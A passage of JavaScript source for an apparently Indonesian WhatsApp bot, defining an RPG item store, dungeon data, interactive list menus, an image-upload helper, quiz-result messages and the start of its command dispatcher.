    id: 'sword_steel',
    name: 'ꜱᴛᴇᴇʟ ʙʟᴀᴅᴇ',
    category: 'ꜱᴇɴᴊᴀᴛᴀ',
    price: 1500,
    description: '𝗣𝗲𝗱𝗮𝗻𝗴 𝗯𝗮𝗷𝗮 𝘁𝗲𝗺𝗽𝗮. +𝟭𝟮 𝗔𝗧𝗞',
    emoji: '🗡️',
    stat: { atk: 12 },
    levelReq: 5
  },
  {
    id: 'sword_dragon',
    name: 'ᴅʀᴀɢᴏɴ ꜱʟᴀʏᴇʀ',
    category: 'ꜱᴇɴᴊᴀᴛᴀ',
    price: 8000,
    description: '𝗣𝗲𝗱𝗮𝗻𝗴 𝗹𝗲𝗴𝗲𝗻𝗱𝗮 𝗽𝗲𝗺𝗯𝘂𝗻𝘂𝗵 𝗻𝗮𝗴𝗮. +𝟯𝟱 𝗔𝗧𝗞',
    emoji: '🔥',
    stat: { atk: 35 },
    levelReq: 20
  },

  {
    id: 'shield_wood',
    name: 'ᴡᴏᴏᴅᴇɴ ꜱʜɪᴇʟᴅ',
    category: 'ᴀʀᴍᴏʀ',
    price: 300,
    description: '𝗧𝗮𝗺𝗲𝗻𝗴 𝗸𝗮𝘆𝘂 𝘀𝗲𝗱𝗲𝗿𝗵𝗮𝗻𝗮. +𝟯 𝗗𝗘𝗙',
    emoji: '🛡️',
    stat: { def: 3 },
    levelReq: 1
  },
  {
    id: 'armor_chain',
    name: 'ᴄʜᴀɪɴᴍᴀɪʟ ᴀʀᴍᴏʀ',
    category: 'ᴀʀᴍᴏʀ',
    price: 1200,
    description: '𝗕𝗮𝗷𝘂 𝗯𝗲𝘀𝗶 𝗿𝗮𝗻𝘁𝗮𝗶. +𝟭𝟬 𝗗𝗘𝗙',
    emoji: '🥋',
    stat: { def: 10 },
    levelReq: 5
  },
  {
    id: 'armor_dragon',
    name: 'ᴅʀᴀɢᴏɴꜱᴄᴀʟᴇ ᴀʀᴍᴏʀ',
    category: 'ᴀʀᴍᴏʀ',
    price: 7500,
    description: '𝗔𝗿𝗺𝗼𝗿 𝘀𝗶𝘀𝗶𝗸 𝗻𝗮𝗴𝗮 𝗹𝗲𝗴𝗲𝗻𝗱𝗮𝗿𝗶𝘀. +𝟯𝟬 𝗗𝗘𝗙',
    emoji: '🐉',
    stat: { def: 30 },
    levelReq: 20
  },

  {
    id: 'potion_hp',
    name: 'ʜᴇᴀʟɪɴɢ ᴘᴏᴛɪᴏɴ',
    category: 'ᴘᴏᴛɪᴏɴ',
    price: 150,
    description: '𝗣𝘂𝗹𝗶𝗵𝗸𝗮𝗻 𝟱𝟬 𝗛𝗣. 𝗕𝗶𝘀𝗮 𝗱𝗶𝗴𝘂𝗻𝗮𝗸𝗮𝗻 𝘀𝗮𝗮𝘁 𝗱𝘂𝗻𝗴𝗲𝗼𝗻.',
    emoji: '🧪',
    stat: { hp: 50 },
    levelReq: 1
  },
  {
    id: 'potion_mega',
    name: 'ᴍᴇɢᴀ ᴘᴏᴛɪᴏɴ',
    category: 'ᴘᴏᴛɪᴏɴ',
    price: 500,
    description: '𝗣𝘂𝗹𝗶𝗵𝗸𝗮𝗻 𝗛𝗣 𝗽𝗲𝗻𝘂𝗵 𝘀𝗲𝗰𝗮𝗿𝗮 𝗶𝗻𝘀𝘁𝗮𝗻.',
    emoji: '💊',
    stat: { hp: 9999 },
    levelReq: 10
  },

  {
    id: 'token_exp',
    name: 'ᴇxᴘ ʙᴏᴏꜱᴛᴇʀ',
    category: 'ꜱᴘᴇꜱɪᴀʟ',
    price: 2000,
    description: '𝗕𝗲𝗿𝗶𝗸𝗮𝗻 +𝟱𝟬𝟬 𝗘𝗫𝗣 𝗹𝗮𝗻𝗴𝘀𝘂𝗻𝗴.',
    emoji: '⭐',
    stat: { exp: 500 },
    levelReq: 1
  },
  {
    id: 'lucky_charm',
    name: 'ʟᴜᴄᴋʏ ᴄʜᴀʀᴍ',
    category: 'ꜱᴘᴇꜱɪᴀʟ',
    price: 3000,
    description: '𝗡𝗮𝗶𝗸𝗸𝗮𝗻 𝘄𝗶𝗻 𝗿𝗮𝘁𝗲 𝗵𝘂𝗻𝘁 𝗷𝗮𝗱𝗶 𝟵𝟬% 𝘂𝗻𝘁𝘂𝗸 𝟱𝘅 𝗯𝗲𝗿𝗯𝘂𝗿𝘂.',
    emoji: '🍀',
    stat: {},
    levelReq: 1
  }
]

const DUNGEONS = [
  {
    id: 'forest',
    name: '🌲 ꜰᴏʀᴇꜱᴛ ᴏꜰ ꜱʜᴀᴅᴏᴡꜱ',
    levelReq: 1,
    boss: { name: 'ᴛʀᴏʟʟ ᴋɪɴɢ', hp: 200, atk: 15, def: 5, emoji: '👹' },
    floors: 3,
    rewards: { exp: 80, gold: 200, itemChance: 0.3, items: ['potion_hp', 'sword_iron'] },
    description: '𝗛𝘂𝘁𝗮𝗻 𝗴𝗲𝗹𝗮𝗽 𝘆𝗮𝗻𝗴 𝗱𝗶𝗵𝗮𝗻𝘁𝘂𝗶 𝗧𝗿𝗼𝗹𝗹 𝗞𝗶𝗻𝗴. 𝗟𝗲𝘃𝗲𝗹 𝟭+',
  },
  {
    id: 'cave',
    name: '⛰️ ᴄʀʏꜱᴛᴀʟ ᴄᴀᴠᴇ',
    levelReq: 5,
    boss: { name: 'ꜱᴛᴏɴᴇ ɢᴏʟᴇᴍ', hp: 500, atk: 30, def: 20, emoji: '🪨' },
    floors: 5,
    rewards: { exp: 200, gold: 500, itemChance: 0.4, items: ['sword_steel', 'armor_chain'] },
    description: '𝗚𝘂𝗮 𝗸𝗿𝗶𝘀𝘁𝗮𝗹 𝗱𝗲𝗻𝗴𝗮𝗻 𝗦𝘁𝗼𝗻𝗲 𝗚𝗼𝗹𝗲𝗺 𝗽𝗲𝗻𝗷𝗮𝗴𝗮. 𝗟𝗲𝘃𝗲𝗹 𝟱+',
  },
  {
    id: 'desert',
    name: '🏜️ ᴅᴇᴀᴅ ᴅᴇꜱᴇʀᴛ',
    levelReq: 8,
    boss: { name: 'ꜱᴀɴᴅ ᴡʏʀᴍ', hp: 750, atk: 45, def: 15, emoji: '🐛' },
    floors: 5,
    rewards: { exp: 300, gold: 750, itemChance: 0.35, items: ['potion_mega', 'sword_steel'] },
    description: '𝗚𝘂𝗿𝘂𝗻 𝘁𝗮𝗻𝗱𝘂𝘀 𝗱𝗲𝗻𝗴𝗮𝗻 𝗰𝗮𝗰𝗶𝗻𝗴 𝗽𝗮𝘀𝗶𝗿 𝗿𝗮𝗸𝘀𝗮𝘀𝗮. 𝗟𝗲𝘃𝗲𝗹 𝟴+',
  },
  {
    id: 'swamp',
    name: '🌿 ᴘᴏɪꜱᴏɴ ꜱᴡᴀᴍᴘ',
    levelReq: 12,
    boss: { name: 'ʙᴏɢ ᴡɪᴛᴄʜ', hp: 900, atk: 55, def: 25, emoji: '🧙' },
    floors: 6,
    rewards: { exp: 420, gold: 1000, itemChance: 0.45, items: ['potion_mega', 'armor_chain'] },
    description: '𝗥𝗮𝘄𝗮 𝗯𝗲𝗿𝗮𝗰𝘂𝗻 𝘁𝗲𝗺𝗽𝗮𝘁 𝗕𝗼𝗴 𝗪𝗶𝘁𝗰𝗵 𝗯𝗲𝗿𝘀𝗲𝗺𝗮𝘆𝗮𝗺. 𝗟𝗲𝘃𝗲𝗹 𝟭𝟮+',
  },
  {
    id: 'volcano',
    name: '🌋 ᴠᴏʟᴄᴀɴᴏ ᴏꜰ ᴅᴇᴀᴛʜ',
    levelReq: 15,
    boss: { name: 'ꜰɪʀᴇ ᴅʀᴀɢᴏɴ', hp: 1200, atk: 80, def: 40, emoji: '🐲' },
    floors: 7,
    rewards: { exp: 600, gold: 1500, itemChance: 0.6, items: ['sword_dragon', 'armor_dragon'] },
    description: '𝗚𝘂𝗻𝘂𝗻𝗴 𝗯𝗲𝗿𝗮𝗽𝗶 𝗱𝗶𝗵𝘂𝗻𝗶 𝗙𝗶𝗿𝗲 𝗗𝗿𝗮𝗴𝗼𝗻 𝗺𝗲𝗺𝗮𝘁𝗶𝗸𝗮𝗻. 𝗟𝗲𝘃𝗲𝗹 𝟭𝟱+',
  },
  {
    id: 'underground',
    name: '🪨 ᴜɴᴅᴇʀɢʀᴏᴜɴᴅ ʟᴀʙʏʀɪɴᴛʜ',
    levelReq: 20,
    boss: { name: 'ꜱʜᴀᴅᴏᴡ ʟᴏʀᴅ', hp: 2000, atk: 110, def: 60, emoji: '👤' },
    floors: 8,
    rewards: { exp: 900, gold: 2500, itemChance: 0.55, items: ['lucky_charm', 'armor_dragon'] },
    description: '𝗟𝗮𝗯𝗶𝗿𝗶𝗻 𝗯𝗮𝘄𝗮𝗵 𝘁𝗮𝗻𝗮𝗵 𝘁𝗮𝗻𝗽𝗮 𝗰𝗮𝗵𝗮𝘆𝗮. 𝗦𝗵𝗮𝗱𝗼𝘄 𝗟𝗼𝗿𝗱 𝗯𝗲𝗿𝗸𝘂𝗮𝘀𝗮. 𝗟𝗲𝘃𝗲𝗹 𝟮𝟬+',
  },
  {
    id: 'shadowland',
    name: '🌑 ꜱʜᴀᴅᴏᴡʟᴀɴᴅ',
    levelReq: 25,
    boss: { name: 'ɴɪɢʜᴛᴍᴀʀᴇ ᴋɪɴɢ', hp: 3500, atk: 150, def: 80, emoji: '👑' },
    floors: 9,
    rewards: { exp: 1400, gold: 3500, itemChance: 0.65, items: ['sword_dragon', 'token_exp'] },
    description: '𝗧𝗮𝗻𝗮𝗵 𝗸𝗲𝗴𝗲𝗹𝗮𝗽𝗮𝗻 𝗮𝗯𝗮𝗱𝗶 𝗱𝗶𝗽𝗶𝗺𝗽𝗶𝗻 𝗡𝗶𝗴𝗵𝘁𝗺𝗮𝗿𝗲 𝗞𝗶𝗻𝗴. 𝗟𝗲𝘃𝗲𝗹 𝟮𝟱+',
  },
  {
    id: 'abyss',
    name: '🕳️ ᴛʜᴇ ᴀʙʏꜱꜱ',
    levelReq: 30,
    boss: { name: 'ᴅᴀʀᴋ ɢᴏᴅ', hp: 5000, atk: 200, def: 100, emoji: '👁️' },
    floors: 10,
    rewards: { exp: 2000, gold: 5000, itemChance: 0.8, items: ['lucky_charm', 'token_exp'] },
    description: '𝗗𝗶𝗺𝗲𝗻𝘀𝗶 𝗸𝗲𝗴𝗲𝗹𝗮𝗽𝗮𝗻 𝗮𝗯𝗮𝗱𝗶. 𝗗𝗮𝗿𝗸 𝗚𝗼𝗱 𝗺𝗲𝗻𝘂𝗻𝗴𝗴𝘂. 𝗟𝗲𝘃𝗲𝗹 𝟯𝟬+',
  }
]

let _similarityCommandIndex = []
let _similarityRegistrySize = -1

function getSimilarityCommandIndex() {
  // elynn.js auto-restart saat source berubah, jadi command case cukup dipindai
  // sekali per proses. Index hanya dibangun ulang bila jumlah plugin berubah.
  if (_similarityCommandIndex.length && _similarityRegistrySize === pluginRegistry.size) {
    return _similarityCommandIndex
  }

  const { names: caseNames } = scanTotalCase()
  _similarityCommandIndex = [...new Set([...caseNames, ...pluginRegistry.keys()])]
  _similarityRegistrySize = pluginRegistry.size
  return _similarityCommandIndex
}

function findClosestCommand(input) {
  if (!input) return null
  return findClosestFast(input, getSimilarityCommandIndex())
}


async function sendAnimated(sock, jid, frames, finalText, quoted = null) {
  const opts = quoted ? { quoted } : {}
  const sent = await sock.sendMessage(jid, { text: frames[0] }, opts)
  const delay = ms => new Promise(r => setTimeout(r, ms))
  for (let i = 1; i < frames.length; i++) {
    await delay(600)
    await sock.sendMessage(jid, {
      text: frames[i],
      edit: sent.key
    })
  }
  await delay(700)
  await sock.sendMessage(jid, {
    text: finalText,
    edit: sent.key
  })
  return sent
}

const LOADING_FRAMES = [
  '⬡ ⬡ ⬡  ʟᴏᴀᴅɪɴɢ...',
  '⬡ ⬡ ⬢  ʟᴏᴀᴅɪɴɢ...',
  '⬡ ⬢ ⬢  ʟᴏᴀᴅɪɴɢ...',
  '⬢ ⬢ ⬢  ᴅᴏɴᴇ!'
]

const BATTLE_FRAMES = [
  '⚔️ ꜱᴀᴅᴀᴘ...',
  '💥 ᴋᴇɴᴀ!',
  '🩸 ᴅᴀᴍᴀɢᴇ!',
  '🎯 ꜰɪɴɪꜱʜ!'
]

const DUNGEON_FRAMES = [
  '🚪 ᴍᴀꜱᴜᴋ ᴅᴜɴɢᴇᴏɴ...',
  '👣 ᴍᴇɴᴊᴇʟᴀᴊᴀʜɪ ʟᴏʀᴏɴɢ...',
  '⚔️ ᴍᴇɴᴇᴍᴜᴋᴀɴ ʙᴏꜱꜱ!',
  '💥 ᴘᴇʀᴛᴇᴍᴘᴜʀᴀɴ ᴇᴘɪᴋ!'
]

async function sendRpgResult(sock, jid, image, caption, offerText, offerCode, quotedMsg) {
  const imagePayload = Buffer.isBuffer(image) ? image : { url: image }
  try {
    await sock.sendMessage(jid, {
      image: imagePayload,
      caption,
      offerText,
      offerCode,
      offerUrl: 'https://elynn.my.id',
      offerExpiration: Date.now() + 86400000,
      nativeFlow: []
    }, { quoted: quotedMsg })
  } catch {
    await sock.sendMessage(jid, {
      text: caption,
      offerText,
      offerCode,
      offerUrl: 'https://elynn.my.id',
      offerExpiration: Date.now() + 86400000,
      nativeFlow: []
    }, { quoted: quotedMsg })
  }
}

const penyimpananPengaturanGrup = {
  get: (jid) => getGroupSettings(jid),
  set: (jid, value) => {
    if (Object.prototype.hasOwnProperty.call(value || {}, 'antilink')) setGroupSetting(jid, 'antilink', !!value.antilink)
    if (Object.prototype.hasOwnProperty.call(value || {}, 'antiporno')) setGroupSetting(jid, 'antiporno', !!value.antiporno)
    return value
  }
}

async function sendStoreCatalog(sock, jid, category, user, allParticipants, fakeEventCombo) {
  const prefix = config.prefix

  let items = STORE_CATALOG
  if (category && category !== 'semua') {
    items = STORE_CATALOG.filter(i => i.category.toLowerCase().includes(category.toLowerCase()))
  }

  if (items.length === 0) {
    return reply(sock, jid, `> ⬣ ᴋᴀᴛᴇɢᴏʀɪ *${category}* ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ.\n> ⬡ ᴋᴀᴛᴇɢᴏʀɪ: \`ꜱᴇɴᴊᴀᴛᴀ\` | \`ᴀʀᴍᴏʀ\` | \`ᴘᴏᴛɪᴏɴ\` | \`ꜱᴘᴇꜱɪᴀʟ\``)
  }

  const grouped = {}
  for (const item of items) {
    if (!grouped[item.category]) grouped[item.category] = []
    grouped[item.category].push(item)
  }

  const sections = Object.entries(grouped).map(([cat, list]) => ({
    title: `✦ ${cat.toUpperCase()}`,
    highlight_label: 'ʙᴇʟɪ',
    rows: list.map(item => ({
      title: `${item.emoji} ${item.name}`,
      id: `${prefix}buy ${item.id}`,
      description: `${item.description} | 💰 ${toRupiah(item.price)} | 𝗟𝘃.${item.levelReq}+`
    }))
  }))

  let catalogText = `> 乂 *𝗦𝗧𝗢𝗥𝗘\n\n`
  catalogText += `╭─[ ✦ *ꜱᴀʟᴅᴏ ᴋᴀᴍᴜ* ]\n│ ⬡ 💰 ${toRupiah(user.gold)}\n│ ⬡ ᴛɪɴɢᴋᴀᴛ : \`${user.level}\`\n╰─⬣\n\n`
  catalogText += `ᴘɪʟɪʜ ɪᴛᴇᴍ ᴅɪ ʙᴀᴡᴀʜ ᴜɴᴛᴜᴋ ʟᴀɴɢꜱᴜɴɢ ʙᴇʟɪ!\n`
  catalogText += `ᴀᴛᴀᴜ: \`${prefix}buy <id_item>\``

  let orderHeader = null
  try {
    const mediaObj = await prepareWAMessageMedia(
      { image: { url: config.menuImage } },
      { upload: sock.waUploadToServer }
    )
    const thumbnail = mediaObj?.imageMessage?.jpegThumbnail
    orderHeader = {
      title: '',
      subtitle: '',
      hasMediaAttachment: false,
      orderMessage: {
        orderId: '99999999',
        thumbnail,
        itemCount: items.length,
        status: 'INQUIRY',
        surface: 'CATALOG',
        message: `★ ${config.botName}`,
        orderTitle: `🛒 ${items.length} Item Tersedia`,
        sellerJid: sock.user.jid,
        token: 'elynn-store-v1',
        totalAmount1000: 0,
        totalCurrencyCode: 'IDR'
      }
    }
  } catch (e) {}

  const interactiveStore = {
    body: { text: catalogText },
    footer: { text: `✦ ${config.botName} — RPG Store` },
    ...(orderHeader ? { header: orderHeader } : {}),
    contextInfo: {
      isForwarded: true,
      forwardingScore: 9999999,
      forwardedNewsletterMessageInfo: {
        newsletterJid: config.channelId,
        newsletterName: config.channelName,
        serverMessageId: 143
      }
    },
    nativeFlowMessage: {
      messageParamsJson: JSON.stringify({
        bottom_sheet: {
          in_thread_buttons_limit: 2,
          divider_indices: [],
          list_title: '乂 𝗗𝗔𝗙𝗧𝗔𝗥 𝗣𝗥𝗢𝗗𝗨𝗞',
          button_title: '🛒 𝗟𝗜𝗛𝗔𝗧 𝗣𝗥𝗢𝗗𝗨𝗞'
        }
      }),
      buttons: [
        {
          name: 'single_select',
          buttonParamsJson: JSON.stringify({
            title: '🛒 𝗣𝗜𝗟𝗜𝗛 𝗜𝗧𝗘𝗠',
            sections
          })
        },
        {
          name: 'quick_reply',
          buttonParamsJson: JSON.stringify({
            display_text: '📦 𝗜𝗡𝗩𝗘𝗡𝗧𝗢𝗥𝗬',
            id: `${prefix}inventory`
          })
        },
        {
          name: 'quick_reply',
          buttonParamsJson: JSON.stringify({
            display_text: '📊 𝗣𝗥𝗢𝗙𝗜𝗟',
            id: `${prefix}profil`
          })
        }
      ]
    }
  }

  const msgStore = generateWAMessageFromContent(jid, {
    viewOnceMessage: {
      message: {
        messageContextInfo: {
          deviceListMetadata: {},
          deviceListMetadataVersion: 2
        },
        interactiveMessage: interactiveStore
      }
    }
  }, { quoted: fakeEventCombo, userJid: sock.user.jid })

  await sock.relayMessage(jid, msgStore.message, { messageId: msgStore.key.id })
}

async function uploadToImgBB(buffer) {
  const FormData = (await import('form-data')).default
  const axiosModule = await import('axios')
  const axiosInst = axiosModule.default || axiosModule
  const form = new FormData()
  form.append('image', buffer.toString('base64'))
  const res = await axiosInst.post(
    `${String(config.imgBB?.apiBase || 'https://api.imgbb.com/1').replace(/\/$/, '')}/upload?key=${encodeURIComponent(config.imgBB?.apiKey || '')}`,
    form,
    { headers: form.getHeaders(), timeout: 30000 }
  )
  if (res.data?.success && res.data?.data?.url) return res.data.data.url
  throw new Error('ImgBB upload failed')
}

async function getImageUrlFromMsg(msg, text) {
  const selfImg = msg.message?.imageMessage || (msg.message?.documentMessage?.mimetype?.includes('image') ? msg.message.documentMessage : null)
  const _vals = Object.values(msg.message || {})
  const quoted = _vals.map(v => v?.contextInfo).find(c => c?.quotedMessage)?.quotedMessage || null
  const quotedImg = quoted ? (quoted.imageMessage || (quoted.documentMessage?.mimetype?.includes('image') ? quoted.documentMessage : null)) : null
  const imgSrc = selfImg || quotedImg
  if (imgSrc) {
    const { downloadContentFromMessage } = await import('elynn-baileys')
    const stream = await downloadContentFromMessage(imgSrc, 'image')
    let buffer = Buffer.from([])
    for await (const chunk of stream) { buffer = Buffer.concat([buffer, chunk]) }
    const url = await uploadToImgBB(buffer)
    return { url, fromUpload: true }
  }

  const urlMatch = (text || '').match(/https?:\/\/\S+/)
  if (urlMatch) return { url: urlMatch[0], fromUpload: false }
  return { url: null, fromUpload: false }
}

async function sendDungeonList(sock, jid, user, allParticipants, fakeEventCombo) {
  const prefix = config.prefix

  const rows = DUNGEONS.map(d => {
    const locked = user.level < d.levelReq
    return {
      title: `${locked ? '🔒' : '✅'} ${d.name}`,
      id: locked ? `${prefix}ping` : `${prefix}dungeon ${d.id}`,
      description: d.description + ` | 🏆 +${d.rewards.exp} 𝗘𝗫𝗣 +${toRupiah(d.rewards.gold)}`
    }
  })

  const dungeonText = `> 乂 *𝗗𝗨𝗡𝗚𝗘𝗢𝗡 𝗟𝗜𝗦𝗧*\n\n╭─[ ✦ *ꜱᴛᴀᴛᴜꜱ* ]\n│ ⬡ ᴛɪɴɢᴋᴀᴛ : \`${user.level}\`\n│ ⬡ ᴄʟᴇᴀʀ : \`${user.dungeonClears || 0}x\`\n╰─⬣\n\nᴘɪʟɪʜ ᴅᴜɴɢᴇᴏɴ ᴜɴᴛᴜᴋ ᴅɪᴍᴀꜱᴜᴋɪ. 🔒 = ʙᴇʟᴜᴍ ᴛᴇʀʙᴜᴋᴀ.`

  let orderHeader = null
  try {
    const mediaObj = await prepareWAMessageMedia(
      { image: { url: config.menuImage } },
      { upload: sock.waUploadToServer }
    )
    const thumbnail = mediaObj?.imageMessage?.jpegThumbnail
    orderHeader = {
      title: '',
      subtitle: '',
      hasMediaAttachment: false,
      orderMessage: {
        orderId: '99999999',
        thumbnail,
        itemCount: DUNGEONS.length,
        status: 'INQUIRY',
        surface: 'CATALOG',
        message: `★ ${config.botName}`,
        orderTitle: `⚔️ ${DUNGEONS.length} Dungeon Tersedia`,
        sellerJid: sock.user.jid,
        token: 'elynn-dungeon-v1',
        totalAmount1000: 0,
        totalCurrencyCode: 'IDR'
      }
    }
  } catch (e) {}

  const interactiveDungeon = {
    body: { text: dungeonText },
    footer: { text: `✦ ${config.botName} — Dungeon System` },
    ...(orderHeader ? { header: orderHeader } : {}),
    contextInfo: {
      isForwarded: true,
      forwardingScore: 9999999,
      forwardedNewsletterMessageInfo: {
        newsletterJid: config.channelId,
        newsletterName: config.channelName,
        serverMessageId: 143
      }
    },
    nativeFlowMessage: {
      messageParamsJson: JSON.stringify({
        bottom_sheet: {
          in_thread_buttons_limit: 2,
          list_title: '乂 𝗣𝗜𝗟𝗜𝗛 𝗗𝗨𝗡𝗚𝗘𝗢𝗡',
          button_title: '⚔️ 𝗠𝗔𝗦𝗨𝗞 𝗗𝗨𝗡𝗚𝗘𝗢𝗡'
        }
      }),
      buttons: [
        {
          name: 'single_select',
          buttonParamsJson: JSON.stringify({
            title: '⚔️ 𝗣𝗜𝗟𝗜𝗛 𝗗𝗨𝗡𝗚𝗘𝗢𝗡',
            sections: [
              {
                title: '✦ 𝗗𝗔𝗙𝗧𝗔𝗥 𝗗𝗨𝗡𝗚𝗘𝗢𝗡',
                highlight_label: 'ᴍᴀꜱᴜᴋ',
                rows
              }
            ]
          })
        },
        {
          name: 'quick_reply',
          buttonParamsJson: JSON.stringify({
            display_text: '📊 𝗣𝗥𝗢𝗙𝗜𝗟',
            id: `${prefix}profil`
          })
        }
      ]
    }
  }

  const msgDungeon = generateWAMessageFromContent(jid, {
    viewOnceMessage: {
      message: {
        messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
        interactiveMessage: interactiveDungeon
      }
    }
  }, { quoted: fakeEventCombo, userJid: sock.user.jid })

  await sock.relayMessage(jid, msgDungeon.message, { messageId: msgDungeon.key.id })
}

export async function handlePollVote(sock, update) {


}

async function finishCCSDRound(sock, jid, g) {
    const correctKey = typeof g.jawaban === 'string' ? g.jawaban.toLowerCase().trim() : ''
    const correctVoters = g.correctVoters || []
    const wrongVoters = g.wrongVoters || []

    const canvas = await buildCCSDCanvas(g.pertanyaan, g.opts, null, correctKey)
    const correctOptText = `${correctKey.toUpperCase()}. ${g.opts[correctKey] || ''}`

    let infoBody = ''
    if (correctVoters.length > 0) {
        const mentionTags = correctVoters.map(j => `@${j.split('@')[0]}`).join(', ')
        infoBody = `│ ⬡ Jawaban benar: *${correctOptText}*\n│ ⬡ Yang jawab BENAR: ${mentionTags}\n│ ⬡ Mantap! Reward udah masuk ke masing-masing`
    } else if (wrongVoters.length > 0) {
        infoBody = `│ ⬡ Jawaban benar: *${correctOptText}*\n│ ⬡ Ga ada yang bener nih, gas lagi!`
    } else {
        infoBody = `│ ⬡ Jawaban benar: *${correctOptText}*\n│ ⬡ Ga ada yang jawab sama sekali :(`
    }

    const finalCaption = `╭─[ 📚 *ʜᴀꜱɪʟ ᴋᴜɪꜱ ꜱᴅ*\n${infoBody}\n╰─⬣\n\n> ⬡ _ᴋᴇᴛɪᴋ \`${config.prefix}ccsd ${g.mapel}\` ᴜɴᴛᴜᴋ ꜱᴏᴀʟ ʙᴇʀɪᴋᴜᴛɴʏᴀ!_`

    const mentionsAll = [...new Set([...correctVoters, ...wrongVoters])]

    await sock.sendMessage(jid, {
        image: canvas,
        caption: finalCaption,
        mentions: mentionsAll,
        contextInfo: {
            isForwarded: true,
            forwardingScore: 9999999,
            forwardedNewsletterMessageInfo: {
                newsletterJid: config.channelId,
                newsletterName: config.channelName,
                serverMessageId: 143
            }
        }
    })
}

// loadAllPlugins() dipanggil SEKALI aja dari index.js (non-blocking, di background
// setelah socket connect) — dulu dipanggil lagi di sini juga, jadi plugin ke-load
// 2x tiap startup (elynn.js ini di-import duluan sama index.js, top-level await-nya
// jalan sebelum index.js sempet manggil punya dia sendiri). pluginRegistry dkk tetep
// bisa dibaca dari sini soalnya itu Map/array module-level yang shared.

config.prefix = getPrefix()

const _SELF_FILE_PATH = fileURLToPath(import.meta.url)
let _caseScanCache = null

function scanTotalCase({ force = false } = {}) {
  if (!force && _caseScanCache) return _caseScanCache

  try {
    const src = readFileSync(_SELF_FILE_PATH, 'utf8')
    const re = /(?:^|\n)\s*case\s+['"]([^'"]+)['"]\s*:/g
    const set = new Set()
    let m
    while ((m = re.exec(src)) !== null) set.add(m[1])
    _caseScanCache = { total: set.size, names: set }
    return _caseScanCache
  } catch {
    return _caseScanCache || { total: 0, names: new Set() }
  }
}

// Warm-up sekali saat startup. Typo command tidak lagi membaca ulang elynn.js (±765 KB).
scanTotalCase({ force: true })
getSimilarityCommandIndex()

const _PLUGINS_DIR_PATH = path.resolve(path.dirname(_SELF_FILE_PATH), 'plugins')
function scanPluginFiles() {
  const result = { byCategory: {}, total: 0 }
  let entries
  try {
    entries = readdirSync(_PLUGINS_DIR_PATH, { withFileTypes: true })
  } catch {
    return result
  }
  for (const ent of entries) {
    if (ent.isDirectory()) {
      const subDir = path.join(_PLUGINS_DIR_PATH, ent.name)
      let files = []
      try { files = readdirSync(subDir) } catch {}
      const count = files.filter(f => /\.(js|ts|mjs|cjs)$/i.test(f)).length
      result.byCategory[ent.name] = count
      result.total += count
    } else if (/\.(js|ts|mjs|cjs)$/i.test(ent.name)) {
      result.byCategory['root'] = (result.byCategory['root'] || 0) + 1
      result.total += 1
    }
  }
  return result
}

export async function processCommand(sock, msg) {
  const _tStartProcessCommand = Date.now()
  const jid = msg.key.remoteJid
  const sender = await resolveSenderPn(sock, msg)
  const prefix = config.prefix

  if (msg.pushName) {
    try { setUserDisplayName(sender, msg.pushName) } catch {}
  }


  let reactDone = async () => {
    try { await sock.sendMessage(msg.key.remoteJid, { react: { text: '⚠️', key: msg.key } }) } catch {}
  }

  const realMsg = unwrapMessageContent(msg.message)

  let body = ''
  if (realMsg) {
    // Jangan memakai Object.keys(realMsg)[0]. Banyak client menaruh
    // messageContextInfo sebelum payload tombol, sehingga label tombol yang
    // terbaca dan buttonId command hilang.
    if (realMsg.interactiveResponseMessage) {
      try {
        const params = JSON.parse(realMsg.interactiveResponseMessage.nativeFlowResponseMessage?.paramsJson || '{}')
        body = params.id || params.button_id || params.selected_id || params.row_id || ''
      } catch (e) { body = '' }
    } else if (realMsg.templateButtonReplyMessage) {
      body = realMsg.templateButtonReplyMessage.selectedId || ''
    } else if (realMsg.buttonsResponseMessage) {
      body = realMsg.buttonsResponseMessage.selectedButtonId || ''
    } else if (realMsg.listResponseMessage) {
      body = realMsg.listResponseMessage.singleSelectReply?.selectedRowId || ''
    }
    if (!body) body = getMessageText(msg) || ''
  }


  config.ownerNumber = getAllOwners()
  const isOwnerMsg = isDynamicOwner(sender)







  if (isSelfMode() && !isOwnerMsg) return
  if (!isOwnerMsg && !isChatScopeAllowed(jid, isGroup)) return

  const pendingHandled = await consumePendingInput({
    sock, jid, sender, msg, body, text: body, prefix, reply, isGroup, isOwnerMsg,
    getMessageText,
    normalizeLid: (j) => normalizeLid(sock, j),
    resolveSenderPn: (m = msg) => resolveSenderPn(sock, m)
  }).catch(async (error) => {
    reportCommandError(sock, { command: 'pending-input', sender, jid, error })
    await reply(sock, jid, `> ❌ Input gagal diproses: ${String(error?.message || error).slice(0, 500)}`, msg).catch(() => {})
    return true
  })
  if (pendingHandled) return







  try {
    await runAllMessagePlugins({
      sock, jid, sender, msg, body, text: body, prefix,
      isOwnerMsg, isGroup, isAdmin, isBotAdmin, msgText,
      axios, config, util, reply,
      sendImage, sendVideo, sendAudio,
      getMessageText,
      normalizeLid: (j) => normalizeLid(sock, j),
      normalizeJidList: (jids) => normalizeJidList(sock, jids),
      resolveSenderPn: (m = msg) => resolveSenderPn(sock, m),
      getTargetJid: (m = msg) => getTargetJid(sock, m),
      resolveJidAliases: (value) => resolveJidAliases(sock, value),
      findGroupParticipant: (participants, target) => findGroupParticipant(sock, participants, target),
      isGroupParticipantAdmin: (participants, target) => isGroupParticipantAdmin(sock, participants, target),
      getParticipantMentionJids,
      getGroupParticipantActionJid: (participants, target) => getGroupParticipantActionJid(sock, participants, target),
      getGroupAdminInfo: (groupJid = jid, groupSender = sender, sourceMsg = msg) => getGroupAdminInfo(sock, groupJid, groupSender, sourceMsg),
      isSimilarityEnabled, setSimilarityEnabled,
      getUser, addExp, addGold, updateUser, addItem, removeItem,
      generateWAMessageFromContent, generateForwardMessageContent, proto,
    })
  } catch (eAllMsgPlug) {
    console.error('[ ✦ PLUG-ALL ] error:', eAllMsgPlug.message)
  }

  if (msg.__automodHandled) return


  const _hasActiveGameEarlyCheck = isGroup(jid) && hasActiveGame(jid)
  const _prefixRequired = isPrefixRequired()



  const _hasPrefix = body && body.startsWith(prefix)
  const _isNoPrefix = !_prefixRequired && body && !_hasPrefix

  if (!body || (!_hasPrefix && !_isNoPrefix)) {
    if (!_hasActiveGameEarlyCheck) return
  }



  const _isCmd = body && (_hasPrefix || _isNoPrefix)
  let rawCmdRaw, argsRaw
  if (_hasPrefix) {
